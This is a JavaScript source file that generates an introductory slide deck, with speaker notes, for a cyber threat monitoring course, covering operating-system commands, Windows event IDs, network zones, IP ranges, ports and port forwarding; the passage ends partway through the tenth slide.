// Day 2 — Lesson deck: Computing and Network Foundations for Threat Monitoring (source: Day02_Presentation_Prompt.txt)
const { Deck, MONO, W, M } = require('./lib');

async function build(outDir) {
  const d = new Deck({ day: 2, fileName: 'Day02_Presentation', title: 'Computing and Network Foundations for Threat Monitoring', subject: 'Day 2 lesson — operating systems, commands, networks, ports, web requests, logs and scripts' });
  const C = d.C, S = d.S;
  const DEMO1 = await d.cue('demo', 'LIVE DEMO 1');
  const DEMO2 = await d.cue('demo', 'LIVE DEMO 2');
  const DEMO3 = await d.cue('demo', 'LIVE DEMO 3');
  const ACT = await d.cue('activity', 'ACTIVITIES 2.1–2.4');

  const th = (t) => ({ text: t, options: { bold: true, color: C.background1, fill: { color: C.text2 }, fontSize: 15, valign: 'middle' } });
  const td = (t, o = {}) => ({ text: t, options: { color: C.text1, fontSize: 15, valign: 'middle', ...o } });

  // 1 — Title with decoded alert
  {
    const s = d.add({ layout: 'DARK', section: 'Why Foundations', title: 'Computing and Network Foundations for Threat Monitoring', time: '2 min',
      say: "Good morning! Yesterday you learned what a SOC analyst does. Today you learn the language the alerts are written in. Look at the alert on the right. It is one line from an endpoint security tool, and by lunchtime you will be able to read every part of it: the process, the parent process that started it, the IP address it connected to, and the port. To read alerts like this you need four foundations: operating systems, networks, web servers and scripts. That is today. There are three short demonstrations in this session, and I will do each one live in the CTM Virtual Lab, so you see the commands and the log reading before you try them this afternoon.",
      do: 'Before the session: open the three demo videos (Day02_Demo1/2/3) so they are ready to play. Assign every trainee a seat number (01–40) and post the CTM Virtual Lab link in the Meet chat: all Day 2 practice and activities happen in the lab, so nobody needs VirtualBox.' });
    await d.titleDecor(s, { kicker: 'CYBER THREAT MONITORING LEVEL I  ·  DAY 2 OF 15', sub: null, photo: null });
    const px = 8.35, pw = W - M - px, py = 0.9;
    s.addShape(S.ROUNDED_RECTANGLE, { x: px, y: py, w: pw, h: 5.7, rectRadius: 0.14, fill: { color: '0E1A2E' }, line: { color: '3A5F8F', width: 1 }, objectName: 'alert-panel' });
    s.addShape(S.ROUNDED_RECTANGLE, { x: px + 0.3, y: py + 0.3, w: 1.15, h: 0.38, rectRadius: 0.19, fill: { color: C.accent4 }, line: { type: 'none' }, objectName: 'sev' });
    d.text(s, 'HIGH', { x: px + 0.3, y: py + 0.3, w: 1.15, h: 0.38, align: 'center', valign: 'middle', fontFace: MONO, fontSize: 12, bold: true, color: C.background1 });
    d.text(s, 'EDR ALERT · WKS-042', { x: px + 1.6, y: py + 0.3, w: pw - 1.8, h: 0.38, fontFace: MONO, fontSize: 12, color: C.accent6, valign: 'middle' });
    const toks = [['PROCESS', 'powershell.exe', C.accent2], ['PARENT', 'winword.exe', C.accent1], ['DESTINATION IP', '203.0.113.50', C.accent3], ['PORT', '443', 'C0392B']];
    const links = ['spawned by', 'connecting to', 'on port'];
    for (let i = 0; i < 4; i++) {
      const y = py + 1.0 + i * 1.18;
      s.addShape(S.ROUNDED_RECTANGLE, { x: px + 0.3, y, w: pw - 0.6, h: 0.78, rectRadius: 0.08, fill: { color: '16263F' }, line: { color: toks[i][2], width: 1.5 }, objectName: 'token' });
      d.text(s, toks[i][0], { x: px + 0.5, y: y + 0.06, w: pw - 1, h: 0.25, fontFace: MONO, fontSize: 10.5, bold: true, color: toks[i][2], charSpacing: 1 });
      d.text(s, toks[i][1], { x: px + 0.5, y: y + 0.3, w: pw - 1, h: 0.42, fontFace: MONO, fontSize: 19, bold: true, color: C.background1, valign: 'middle' });
      if (i < 3) d.text(s, '↓ ' + links[i], { x: px + 0.5, y: y + 0.8, w: pw - 1, h: 0.36, fontFace: MONO, fontSize: 12, color: C.accent6, valign: 'middle', italic: true });
    }
  }

  // 2 — Objectives
  {
    const s = d.add({ section: 'Why Foundations', tag: 'Objectives', title: 'Learning Objectives', time: '2 min',
      say: "By the end of today you will be able to do five things. Use basic Windows and Linux commands to check system, process and network information. Describe how LANs, WANs, routers, firewalls and DMZs are arranged in an organization. Explain IP addresses, ports, protocols and port forwarding. Explain how a web request travels from a browser to a web server and how it gets logged. And read a simple Python or PowerShell script and explain what it does, before you ever run it. Each objective has a hands-on activity this afternoon.",
      ask: "Which of the five sounds the most technical to you? We'll make sure that one gets extra attention." });
    const objs = [['FaTerminal', 'Use Windows and Linux commands to check system, process and network info', '2.1'], ['FaNetworkWired', 'Describe how LANs, WANs, routers, firewalls and DMZs fit together', '2.2'], ['FaRoute', 'Explain IP addresses, ports, protocols and port forwarding', '2.2'], ['FaGlobe', 'Explain how a web request travels and how it is logged', '2.3'], ['FaCode', 'Read a simple script and explain what it does', '2.4']];
    const cw = (W - 2 * M - 4 * 0.25) / 5;
    for (let i = 0; i < 5; i++) {
      const x = M + i * (cw + 0.25);
      d.card(s, x, 1.85, cw, 4.6, { fill: i % 2 ? C.background2 : C.background1, line: i % 2 ? undefined : 'D5E0EE', flat: true });
      d.text(s, String(i + 1).padStart(2, '0'), { x: x + 0.25, y: 2.05, w: 1, h: 0.6, fontFace: MONO, fontSize: 28, bold: true, color: C.accent6 });
      await d.iconCircle(s, objs[i][0], x + 0.25, 2.85, 0.8, C.text2);
      d.text(s, objs[i][1], { x: x + 0.25, y: 3.85, w: cw - 0.45, h: 1.9, fontSize: 17, color: C.text2 });
      s.addShape(S.ROUNDED_RECTANGLE, { x: x + 0.25, y: 5.85, w: 1.35, h: 0.4, rectRadius: 0.2, fill: { color: C.text2 }, line: { type: 'none' }, objectName: 'act-chip' });
      d.text(s, 'Activity ' + objs[i][2], { x: x + 0.25, y: 5.85, w: 1.35, h: 0.4, align: 'center', valign: 'middle', fontSize: 12, bold: true, color: C.background1 });
    }
  }

  // 3 — Why foundations matter: decode the alert
  {
    const s = d.add({ section: 'Why Foundations', tag: 'Why foundations', title: 'Why Foundations Matter', time: '6 min',
      say: "Let's decode the title-slide alert together. powershell.exe is the process: a Windows scripting tool that administrators use every day. winword.exe is its parent, the program that started it: Microsoft Word. Why would a Word document start PowerShell? Normally it wouldn't. That pattern is common when someone opens a malicious attachment. 203.0.113.50 is a public IP address the computer connected to, and 443 is the HTTPS port, ordinary web traffic, which is exactly why attackers like hiding there. You could only judge this because you knew the OS, the network, and the scripting. The Competency Standards list these as Required Knowledge 1.1 to 1.4.",
      ask: "Which single part of this alert makes you most suspicious, and why?" });
    d.terminal(s, M, 1.8, W - 2 * M, 1.05, [[{ text: 'ALERT  ', color: 'C0392B', bold: true }, { text: 'powershell.exe', color: 'F2C14E', bold: true }, { text: ' spawned by ' }, { text: 'winword.exe', color: '6FA8DC', bold: true }, { text: ' connecting to ' }, { text: '203.0.113.50', color: '93C47D', bold: true }, { text: ':' }, { text: '443', color: 'E06666', bold: true }]], { fontSize: 19, title: 'endpoint-security · WKS-042 · 09:41:07' });
    const cards = [['PROCESS', 'powershell.exe', 'Windows scripting tool. Normal for admins.', C.accent2, '1.1 + 1.3'], ['PARENT', 'winword.exe', 'Word should not start PowerShell. Red flag.', C.accent1, '1.1'], ['DESTINATION', '203.0.113.50', 'Public, unknown IP. Who is it?', C.accent3, '1.4'], ['PORT', '443', 'HTTPS: hides in normal web traffic.', C.accent4, '1.2 + 1.4']];
    const cw = (W - 2 * M - 0.9) / 4;
    for (let i = 0; i < 4; i++) {
      const x = M + i * (cw + 0.3);
      d.card(s, x, 3.2, cw, 2.6, { fill: C.background1, line: 'D5E0EE' });
      s.addShape(S.OVAL, { x: x + 0.25, y: 3.42, w: 0.22, h: 0.22, fill: { color: cards[i][3] }, line: { type: 'none' }, objectName: 'key-dot' });
      d.text(s, cards[i][0], { x: x + 0.58, y: 3.35, w: cw - 0.8, h: 0.35, fontFace: MONO, fontSize: 12, bold: true, color: C.accent5, charSpacing: 1, valign: 'middle' });
      d.text(s, cards[i][1], { x: x + 0.25, y: 3.8, w: cw - 0.5, h: 0.5, fontFace: MONO, fontSize: 18, bold: true, color: C.text2 });
      d.text(s, cards[i][2], { x: x + 0.25, y: 4.35, w: cw - 0.5, h: 0.95, fontSize: 16, color: C.text1 });
      d.text(s, 'RK ' + cards[i][4], { x: x + 0.25, y: 5.35, w: cw - 0.5, h: 0.3, fontFace: MONO, fontSize: 11, color: C.accent1, bold: true });
    }
    const rk = [['1.1', 'Windows, macOS, Linux'], ['1.2', 'Web server architecture'], ['1.3', 'Scripting languages'], ['1.4', 'LAN, WAN, port forwarding']];
    d.text(s, 'REQUIRED KNOWLEDGE', { x: M, y: 6.1, w: 2.4, h: 0.5, fontFace: MONO, fontSize: 12, bold: true, color: C.accent5, valign: 'middle' });
    let rx = M + 2.45;
    const rw = (W - M - rx - 0.45) / 4;
    for (const [n, t] of rk) {
      s.addShape(S.ROUNDED_RECTANGLE, { x: rx, y: 6.1, w: rw, h: 0.5, rectRadius: 0.25, fill: { color: C.background2 }, line: { type: 'none' }, objectName: 'rk-chip' });
      d.text(s, [{ text: n + '  ', options: { fontFace: MONO, bold: true, color: C.accent1 } }, { text: t, options: { color: C.text2 } }], { x: rx + 0.15, y: 6.1, w: rw - 0.25, h: 0.5, fontSize: 13, valign: 'middle', align: 'center' });
      rx += rw + 0.15;
    }
  }

  // 4 — Operating systems
  {
    const s = d.add({ section: 'Operating Systems', tag: 'Operating systems', title: 'Operating Systems in the Enterprise', time: '8 min',
      say: "Three operating systems show up in almost every organization. Windows runs most office PCs and the Active Directory servers that control user accounts; its admin account is Administrator, and its logs live in Event Viewer, mainly the Security, System and Application logs. Linux runs most web servers, cloud servers and security tools; the admin is root, which you use through sudo, and the logs are text files in slash var slash log, like auth.log and syslog. macOS is common on executive and design laptops; it keeps a unified log you read with the Console app. Each has built-in security: Defender and Windows Firewall; iptables or nftables with AppArmor or SELinux; and XProtect with Gatekeeper.",
      ask: "An alert says many failed logins on a Linux web server. Which log file would you check first?" });
    const hdr = ['', 'Windows', 'Linux', 'macOS'];
    const rows = [
      ['Common use', 'Office PCs, Active Directory servers', 'Web servers, cloud, security tools', 'Executive and design laptops'],
      ['Admin account', 'Administrator', 'root (via sudo)', 'admin user / root'],
      ['Main logs', 'Event Viewer: Security, System, Application', '/var/log/ (auth.log, syslog)', 'Console app, unified log'],
      ['Built-in security', 'Microsoft Defender, Windows Firewall', 'iptables/nftables, AppArmor/SELinux', 'XProtect, Gatekeeper'],
    ];
    const icons = [null, 'FaWindows', 'FaLinux', 'FaApple'];
    const colW = [2.3, 3.28, 3.28, 3.27];
    let x = M;
    for (let c = 1; c < 4; c++) {
      x = M + colW.slice(0, c).reduce((a, b) => a + b, 0);
      await d.iconCircle(s, icons[c], x + 0.15, 1.75, 0.62, C.text2);
      d.text(s, hdr[c], { x: x + 0.9, y: 1.75, w: colW[c] - 1.0, h: 0.62, fontSize: 21, bold: true, color: C.text2, valign: 'middle' });
    }
    const tbl = rows.map((r, i) => r.map((t, j) => j === 0 ? td(t, { bold: true, color: C.text2, fill: { color: C.background2 } }) : td(t, { fontFace: i === 2 ? MONO : undefined, fontSize: i === 2 ? 14 : 15, fill: { color: i % 2 ? C.background2 : C.background1 } })));
    s.addTable(tbl, { x: M, y: 2.6, w: W - 2 * M, colW, rowH: 0.95, border: { type: 'solid', pt: 0.75, color: 'D5E0EE' }, margin: [4, 8, 4, 8], objectName: 'os-table' });
  }

  // 5 — Commands (DEMO 1)
  {
    const s = d.add({ section: 'Operating Systems', tag: 'Operating systems', cue: DEMO1, title: 'Must-Know Monitoring Commands', time: '15 min (incl. live demo)',
      say: "These are the commands an analyst uses to check a host when an alert comes in. Each row is one question you want answered, with the Windows command on the left and the Linux or macOS command on the right. What is this machine's IP address? ipconfig slash all, or ip a. What is it connected to right now? netstat dash ano, or ss dash tunap. What is running? tasklist or Get-Process, or ps aux. What system is this? systeminfo, or uname dash a and hostnamectl. Who is logged in? query user, or who and last. Can it reach the network? ping and tracert, or traceroute. And DNS lookups with nslookup or dig. Now let's watch them being used on a lab workstation and a Linux VM.",
      ask: "After the video: which command shows you which program owns a listening port on Windows?",
      do: 'DEMONSTRATE LIVE in the CTM Virtual Lab Workspace (Windows and Ubuntu demo tabs), following Day02_Live_Demo_Script, Demo 1. Pause after the netstat and ss steps so trainees can spot the listening ports. The video Day02_Demo1_Monitoring_Commands.mp4 is the reviewer trainees can rewatch in the lab.' });
    const rows = [['Show IP configuration', 'ipconfig /all', 'ip a   (macOS: ifconfig)'], ['Show active connections', 'netstat -ano', 'ss -tunap   (macOS: netstat -an)'], ['List running processes', 'tasklist  /  Get-Process', 'ps aux'], ['System information', 'systeminfo', 'uname -a,  hostnamectl'], ['Who is logged in', 'query user', 'who,  last'], ['Test connectivity', 'ping,  tracert', 'ping,  traceroute'], ['DNS lookup', 'nslookup example.com', 'dig example.com']];
    const tbl = [[th('Purpose'), th('Windows (CMD / PowerShell)'), th('Linux / macOS')]].concat(rows.map((r, i) => [td(r[0], { bold: true, color: C.text2, fill: { color: i % 2 ? C.background2 : C.background1 } }), td(r[1], { fontFace: MONO, fontSize: 15, color: C.accent1, bold: true, fill: { color: i % 2 ? C.background2 : C.background1 } }), td(r[2], { fontFace: MONO, fontSize: 15, color: C.accent3, bold: true, fill: { color: i % 2 ? C.background2 : C.background1 } })]));
    s.addTable(tbl, { x: M, y: 1.8, w: W - 2 * M, colW: [3.3, 4.4, 4.43], rowH: 0.56, border: { type: 'solid', pt: 0.75, color: 'D5E0EE' }, margin: [3, 10, 3, 10], objectName: 'cmd-table' });
    await d.iconAt(s, 'FaCirclePlay', M, 6.68, 0.28, '548235');
    d.text(s, [{ text: 'Live demo  ', options: { bold: true, color: C.accent3 } }, { text: 'CTM Virtual Lab Workspace · reviewer video: Day02_Demo1_Monitoring_Commands.mp4', options: { color: C.accent5 } }], { x: M + 0.4, y: 6.62, w: 10, h: 0.4, fontSize: 13, valign: 'middle' });
  }

  // 6 — Windows Event IDs
  {
    const s = d.add({ section: 'Operating Systems', tag: 'Operating systems', title: 'Windows Event IDs Every Analyst Should Know', time: '8 min',
      say: "Windows writes a numbered event for almost everything that happens. You do not need hundreds; these six cover a huge part of your daily alerts. 4624 is a successful logon, and 4625 is a failed logon. 4688 means a new process was created, which is how you see PowerShell being launched. 4720 means a user account was created, and 4732 means a user was added to a security group, for example, someone added to Administrators. And 1116 and 1117 come from Microsoft Defender: malware detected, and action taken. Now the analyst trick: look at sequences. Many 4625 failures followed by one 4624 success from the same source can mean a password was guessed.",
      ask: "You see 4720 and then 4732 for the same new account at 2 AM. What story might that tell?" });
    const ids = [['4624', 'Successful logon', C.accent3, 'FaRightToBracket'], ['4625', 'Failed logon', C.accent2, 'FaUserXmark'], ['4688', 'New process created', C.accent1, 'FaGears'], ['4720', 'User account created', C.text2, 'FaUserPlus'], ['4732', 'User added to a security group', C.text2, 'FaUsersGear'], ['1116 / 1117', 'Defender: malware detected / action taken', C.accent4, 'FaVirus']];
    const cw = (W - 2 * M - 0.6) / 3, ch = 1.75;
    for (let i = 0; i < 6; i++) {
      const x = M + (i % 3) * (cw + 0.3), y = 1.8 + Math.floor(i / 3) * (ch + 0.25);
      d.card(s, x, y, cw, ch, { fill: C.background2, flat: true });
      await d.iconCircle(s, ids[i][3], x + cw - 0.95, y + 0.3, 0.65, ids[i][2]);
      d.text(s, ids[i][0], { x: x + 0.3, y: y + 0.22, w: cw - 1.3, h: 0.75, fontFace: MONO, fontSize: i === 5 ? 28 : 36, bold: true, color: ids[i][2], valign: 'middle' });
      d.text(s, ids[i][1], { x: x + 0.3, y: y + 1.0, w: cw - 0.5, h: 0.65, fontSize: 16, color: C.text2, bold: true });
    }
    s.addShape(S.ROUNDED_RECTANGLE, { x: M, y: 5.85, w: W - 2 * M, h: 0.85, rectRadius: 0.1, fill: { color: C.text2 }, line: { type: 'none' }, objectName: 'pattern-callout' });
    d.text(s, [{ text: 'PATTERN  ', options: { fontFace: MONO, bold: true, color: C.accent6 } }, { text: '4625 ×20', options: { fontFace: MONO, bold: true, color: 'F2C14E' } }, { text: '  then  ', options: { color: C.background1 } }, { text: '4624', options: { fontFace: MONO, bold: true, color: '93C47D' } }, { text: '  from the same source = possible guessed password', options: { color: C.background1 } }], { x: M + 0.35, y: 5.85, w: W - 2 * M - 0.7, h: 0.85, fontSize: 18, valign: 'middle' });
  }

  // 7 — Network building blocks
  {
    const s = d.add({ section: 'Networks', tag: 'Networks', title: 'Network Building Blocks', time: '10 min',
      say: "Here is how a typical organization's network fits together. The office devices, PCs, printers and internal servers, sit on the LAN, the local area network, connected by a switch. A router connects different networks and forwards traffic between them. Between the internet and everything inside sits the firewall, allowing or blocking traffic based on rules. Public-facing servers, like the website and the mail gateway, go into a separate zone called the DMZ, the demilitarized zone, so if one of them is hacked the internal LAN is still protected. Branches connect over the WAN, the wide area network, usually through an encrypted VPN tunnel. This afternoon, in Activity 2.2, you will find these zones yourself in a real-looking topology.",
      ask: "Why put the web server in the DMZ instead of the LAN next to the database?" });
    const node = async (x, y, w, h, ic, label, sub, fill, color = 'FFFFFF') => {
      d.card(s, x, y, w, h, { fill, flat: true });
      await d.iconAt(s, ic, x + 0.2, y + (h - 0.42) / 2, 0.42, color);
      d.text(s, [{ text: label, options: { bold: true, fontSize: 15, breakLine: !!sub } }, ...(sub ? [{ text: sub, options: { fontSize: 11.5 } }] : [])], { x: x + 0.72, y, w: w - 0.8, h, valign: 'middle', color: color === 'FFFFFF' ? C.background1 : C.text2 });
    };
    s.addShape(S.CLOUD, { x: M, y: 3.05, w: 1.9, h: 1.3, fill: { color: C.background2 }, line: { color: C.accent6, width: 1.5 }, objectName: 'internet' });
    d.text(s, 'INTERNET', { x: M, y: 3.05, w: 1.9, h: 1.3, align: 'center', valign: 'middle', fontFace: MONO, fontSize: 13, bold: true, color: C.text2 });
    await node(2.9, 3.25, 1.75, 0.9, 'FaRoute', 'Router', null, C.accent5);
    await node(5.0, 3.15, 1.95, 1.1, 'FaShieldHalved', 'Firewall', 'allow / block', C.accent4);
    // DMZ zone
    s.addShape(S.ROUNDED_RECTANGLE, { x: 7.45, y: 1.75, w: 5.28, h: 1.6, rectRadius: 0.1, fill: { color: 'FFF8E6' }, line: { color: C.accent2, width: 1.25, dashType: 'dash' }, objectName: 'zone-dmz' });
    d.text(s, 'DMZ · public-facing', { x: 7.65, y: 1.82, w: 4, h: 0.3, fontFace: MONO, fontSize: 11.5, bold: true, color: C.accent2 });
    await node(7.65, 2.2, 2.3, 0.9, 'FaGlobe', 'Web server', null, C.background1, '1F3864');
    await node(10.2, 2.2, 2.3, 0.9, 'FaEnvelope', 'Mail gateway', null, C.background1, '1F3864');
    // LAN zone
    s.addShape(S.ROUNDED_RECTANGLE, { x: 7.45, y: 3.6, w: 5.28, h: 2.05, rectRadius: 0.1, fill: { color: 'EAF2FA' }, line: { color: C.accent1, width: 1.25, dashType: 'dash' }, objectName: 'zone-lan' });
    d.text(s, 'LAN · internal', { x: 7.65, y: 3.67, w: 4, h: 0.3, fontFace: MONO, fontSize: 11.5, bold: true, color: C.accent1 });
    await node(7.65, 4.05, 1.85, 0.75, 'FaNetworkWired', 'Switch', null, C.text2);
    await node(9.75, 4.05, 2.75, 0.75, 'FaDesktop', 'User PCs', null, C.background1, '1F3864');
    await node(9.75, 4.85, 2.75, 0.7, 'FaServer', 'Servers, database', null, C.background1, '1F3864');
    // Branch over WAN/VPN
    await node(2.65, 5.6, 2.3, 0.9, 'FaBuilding', 'Branch office', 'LAN', C.background2, '1F3864');
    s.addShape(S.LINE, { x: M + 1.9, y: 3.7, w: 1.0, h: 0, line: { color: C.accent5, width: 2 }, objectName: 'link' });
    s.addShape(S.LINE, { x: 4.65, y: 3.7, w: 0.35, h: 0, line: { color: C.accent5, width: 2 }, objectName: 'link' });
    s.addShape(S.LINE, { x: 6.95, y: 2.65, w: 0.7, h: 0.85, flipV: true, line: { color: C.accent2, width: 2 }, objectName: 'link-dmz' });
    s.addShape(S.LINE, { x: 6.95, y: 3.9, w: 0.7, h: 0.53, line: { color: C.accent1, width: 2 }, objectName: 'link-lan' });
    s.addShape(S.LINE, { x: 9.5, y: 4.43, w: 0.25, h: 0, line: { color: C.accent5, width: 1.5 }, objectName: 'link' });
    s.addShape(S.LINE, { x: 3.775, y: 4.15, w: 0, h: 1.45, line: { color: C.accent3, width: 2.5, dashType: 'dash' }, objectName: 'vpn' });
    d.text(s, 'WAN · VPN tunnel', { x: 3.95, y: 4.65, w: 1.9, h: 0.5, fontFace: MONO, fontSize: 11.5, bold: true, color: C.accent3 });
    d.text(s, [{ text: 'LAN ', options: { bold: true, color: C.text2 } }, { text: 'one site  ·  ' }, { text: 'WAN ', options: { bold: true, color: C.text2 } }, { text: 'links sites  ·  ' }, { text: 'DMZ ', options: { bold: true, color: C.text2 } }, { text: 'public servers, kept apart  ·  ' }, { text: 'VPN ', options: { bold: true, color: C.text2 } }, { text: 'encrypted tunnel' }], { x: 5.55, y: 5.95, w: W - M - 5.55, h: 0.75, fontSize: 14, color: C.accent5, valign: 'middle' });
  }

  // 8 — IP addresses
  {
    const s = d.add({ section: 'Networks', tag: 'Networks', title: 'IP Addresses: Private vs Public', time: '8 min',
      say: "Every device on a network has an IP address. Some ranges are reserved as private: 10 dot anything, 172 dot 16 through 172 dot 31, and 192 dot 168. Private addresses are used inside organizations and are not routable on the internet. Everything else is public and reachable from the internet. Why does this matter to you? When you see traffic from an unknown public IP going to an internal server, that deserves attention. One more thing: in our training files we use special documentation ranges, 192.0.2, 198.51.100 and 203.0.113. They are reserved for examples, so our labs never point at a real person's computer. Let's practice: private or public?",
      ask: "Go through the four practice addresses on the right. Call out private or public for each before I reveal it." });
    const lw = 5.9;
    d.card(s, M, 1.8, lw, 2.9, { fill: C.text2, flat: true });
    d.text(s, 'PRIVATE  ·  inside organizations', { x: M + 0.35, y: 2.0, w: lw - 0.7, h: 0.3, fontFace: MONO, fontSize: 12, bold: true, color: C.accent6 });
    ['10.0.0.0/8', '172.16.0.0/12', '192.168.0.0/16'].forEach((r, i) => d.text(s, r, { x: M + 0.35, y: 2.45 + i * 0.6, w: lw - 0.7, h: 0.55, fontFace: MONO, fontSize: 24, bold: true, color: C.background1, valign: 'middle' }));
    d.text(s, 'Not routable on the internet', { x: M + 0.35, y: 4.2, w: lw - 0.7, h: 0.35, fontSize: 15, color: C.accent6, italic: true });
    d.card(s, M, 4.9, lw, 1.8, { fill: C.background2, flat: true });
    d.text(s, 'PUBLIC  ·  reachable from the internet', { x: M + 0.35, y: 5.05, w: lw - 0.7, h: 0.3, fontFace: MONO, fontSize: 12, bold: true, color: C.accent1 });
    d.text(s, 'Unknown public IP reaching an internal server? Look closer.', { x: M + 0.35, y: 5.38, w: lw - 0.7, h: 0.55, fontSize: 15.5, color: C.text2, bold: true });
    d.text(s, [{ text: 'Our samples use documentation ranges: ', options: { color: C.accent5 } }, { text: '192.0.2.x  198.51.100.x  203.0.113.x', options: { fontFace: MONO, color: C.text2, bold: true } }], { x: M + 0.35, y: 6.0, w: lw - 0.5, h: 0.6, fontSize: 12.5 });
    const qx = M + lw + 0.5, qw = W - M - qx;
    d.text(s, 'PRIVATE OR PUBLIC?', { x: qx, y: 1.85, w: qw, h: 0.35, fontFace: MONO, fontSize: 13, bold: true, color: C.accent2, charSpacing: 1 });
    const qs = [['10.10.20.15', 'Private', 'teller PC', C.accent1], ['8.8.8.8', 'Public', 'public DNS', C.accent3], ['172.16.10.5', 'Private', 'DMZ server', C.accent1], ['203.0.113.77', 'Public', 'doc range', C.accent3]];
    for (let i = 0; i < 4; i++) {
      const y = 2.35 + i * 1.08;
      d.card(s, qx, y, qw, 0.9, { fill: C.background1, line: 'D5E0EE', flat: true });
      d.text(s, qs[i][0], { x: qx + 0.3, y, w: 2.6, h: 0.9, fontFace: MONO, fontSize: 22, bold: true, color: C.text2, valign: 'middle' });
      s.addShape(S.ROUNDED_RECTANGLE, { x: qx + 2.95, y: y + 0.22, w: 1.25, h: 0.46, rectRadius: 0.23, fill: { color: qs[i][3] }, line: { type: 'none' }, objectName: 'answer-chip' });
      d.text(s, qs[i][1], { x: qx + 2.95, y: y + 0.22, w: 1.25, h: 0.46, align: 'center', valign: 'middle', fontSize: 14, bold: true, color: C.background1 });
      d.text(s, qs[i][2], { x: qx + 4.35, y, w: qw - 4.45, h: 0.9, fontSize: 14, color: C.accent5, valign: 'middle', italic: true });
    }
  }

  // 9 — Ports and protocols
  {
    const s = d.add({ section: 'Networks', tag: 'Networks', title: 'Ports and Protocols', time: '8 min',
      say: "If an IP address is the building, the port is the door number. Ports are numbered from 0 to 65535, and well-known services use standard ports. Here are the ones you will see in alerts every week. 22 is SSH, remote administration on Linux; lots of failed logins there usually means brute force. 25 and 587 are SMTP, email sending. 53 is DNS. 80 and 443 are web traffic, and remember, most malware also hides there. 445 is SMB, Windows file sharing, which worms use to spread. The two amber rows are the ones I want you to memorize as 'never from the internet': 3389, Remote Desktop, and the database ports 3306 and 1433.",
      ask: "You see inbound traffic from the internet to port 3389 on a server. What is your first thought?" });
    const rows = [['22', 'SSH', 'Remote admin on Linux; many failed logins = brute force', false], ['25 / 587', 'SMTP', 'Email sending; unusual volume may mean a spam bot', false], ['53', 'DNS', 'Name lookups; very long or frequent queries may be tunneling', false], ['80 / 443', 'HTTP / HTTPS', 'Web traffic; most malware also hides here', false], ['445', 'SMB', 'Windows file sharing; worms use it to spread', false], ['3389', 'RDP', 'Remote Desktop; never expose directly to the internet', true], ['3306 / 1433', 'MySQL / MS SQL', 'Databases; should not be internet-facing', true]];
    const tbl = [[th('Port'), th('Service'), th('Monitoring note')]].concat(rows.map((r) => { const f = { fill: { color: r[3] ? 'FFF4D6' : C.background1 } }; return [td(r[0], { fontFace: MONO, fontSize: 18, bold: true, color: r[3] ? C.accent2 : C.text2, ...f }), td(r[1], { bold: true, color: C.text2, ...f }), td(r[2], f)]; }));
    s.addTable(tbl, { x: M, y: 1.8, w: W - 2 * M, colW: [2.2, 2.5, 7.43], rowH: 0.58, border: { type: 'solid', pt: 0.75, color: 'D5E0EE' }, margin: [3, 10, 3, 10], objectName: 'port-table' });
    await d.iconAt(s, 'FaTriangleExclamation', M, 6.68, 0.28, 'BF8F00');
    d.text(s, [{ text: 'Amber rows: ', options: { bold: true, color: C.accent2 } }, { text: 'services that should never be reachable straight from the internet', options: { color: C.accent5 } }], { x: M + 0.4, y: 6.62, w: 10, h: 0.4, fontSize: 13, valign: 'middle' });
  }

  // 10 — Port forwarding
  {
    const s = d.add({ section: 'Networks', tag: 'Networks', title: 'Port Forwarding Explained', time: '8 min',
      say: "Port forwarding, also called a NAT rule or publishing, tells the firewall: when traffic arrives on this public IP and port, send it to this internal IP and port. In the example, anyone on the internet who visits 203.0.113.10 on port 443 is forwarded to the web server at 10.10.20.5 on port 443. That is a normal, intended rule. But think of every forwarded port as a door from the internet into the building. A rule that forwards port 3389 straight to an internal machine exposes Remote Desktop to every attacker in the world. A rule forwarding 3306 exposes a database. Rules like these are often added as 'temporary, for a vendor' and then forgotten.",
      ask: "Your firewall review shows a rule forwarding public port 3306 to the core banking database 'for mobile app testing'. Acceptable or risky? Why?" });
    const y = 2.0;
    await d.iconCircle(s, 'FaGlobe', M, y + 0.15, 0.9, C.accent5);
    d.text(s, 'Internet user', { x: M - 0.2, y: y + 1.1, w: 1.3, h: 0.35, align: 'center', fontSize: 13, color: C.accent5, bold: true });
    s.addShape(S.ROUNDED_RECTANGLE, { x: 2.2, y, w: 3.0, h: 1.2, rectRadius: 0.1, fill: { color: C.background2 }, line: { type: 'none' }, objectName: 'public-ip' });
    d.text(s, [{ text: 'PUBLIC', options: { fontFace: MONO, fontSize: 11, bold: true, color: C.accent5, breakLine: true } }, { text: '203.0.113.10:443', options: { fontFace: MONO, fontSize: 18, bold: true, color: C.text2 } }], { x: 2.35, y, w: 2.8, h: 1.2, valign: 'middle' });
    await d.iconCircle(s, 'FaShieldHalved', 5.75, y + 0.1, 1.0, C.accent4);
    d.text(s, 'Firewall NAT rule', { x: 5.35, y: y + 1.15, w: 1.8, h: 0.35, align: 'center', fontSize: 13, color: C.accent4, bold: true });
    s.addShape(S.ROUNDED_RECTANGLE, { x: 7.3, y, w: 3.0, h: 1.2, rectRadius: 0.1, fill: { color: 'EAF2E3' }, line: { type: 'none' }, objectName: 'internal-ip' });
    d.text(s, [{ text: 'INTERNAL', options: { fontFace: MONO, fontSize: 11, bold: true, color: C.accent3, breakLine: true } }, { text: '10.10.20.5:443', options: { fontFace: MONO, fontSize: 18, bold: true, color: C.text2 } }], { x: 7.45, y, w: 2.8, h: 1.2, valign: 'middle' });
    await d.iconCircle(s, 'FaServer', 10.95, y + 0.15, 0.9, C.accent3);
    d.text(s, 'Web server (DMZ)', { x: 10.55, y: y + 1.1, w: 1.7, h: 0.35, align: 'center', fontSize: 13, color: C.accent3, bold: true });
    for (const [x1, x2] of [[1.55, 2.2], [5.2, 5.75], [6.75, 7.3], [10.3, 10.95]]) d.arrow(s, x1, y + 0.6, x2, y + 0.6, d.C.accent5, 2.5);
    s.addShape(S.ROUNDED_RECTANGLE, { x: 10.95 + 0.9 - 0.4, y: y - 0.25, w: 0.8, h: 0.4, rectRadius: 0.2, fill: { color: C.accent3 }, line: { type: 'none' }, objectName: 'ok-chip' });
    d.text(s, 'OK', { x: 10.95 + 0.9 - 0.4, y: y - 0.25, w: 0.8, h: 0.4, align: 'center', valign: 'middle', fontSize: 13, bold: true, color: C.background1 });
    d.text(s, 'RISKY RULES TO FLAG', { x: M, y: 4.0, w: 6, h: 0.35, fontFace: MONO, fontSize: 13, bold: true, color: C.accent4, charSpacing: 1 });
    const risky = [['public :3389', 'internal RDP', 'Remote Desktop open to the whole internet', 'FaDesktop'], ['public :3306', 'internal database', 'Customer data one password away from attackers', 'FaDatabase']];
    const rw = (W - 2 * M - 0.4) / 2;
    for (let i = 0; i < 2; i++) {
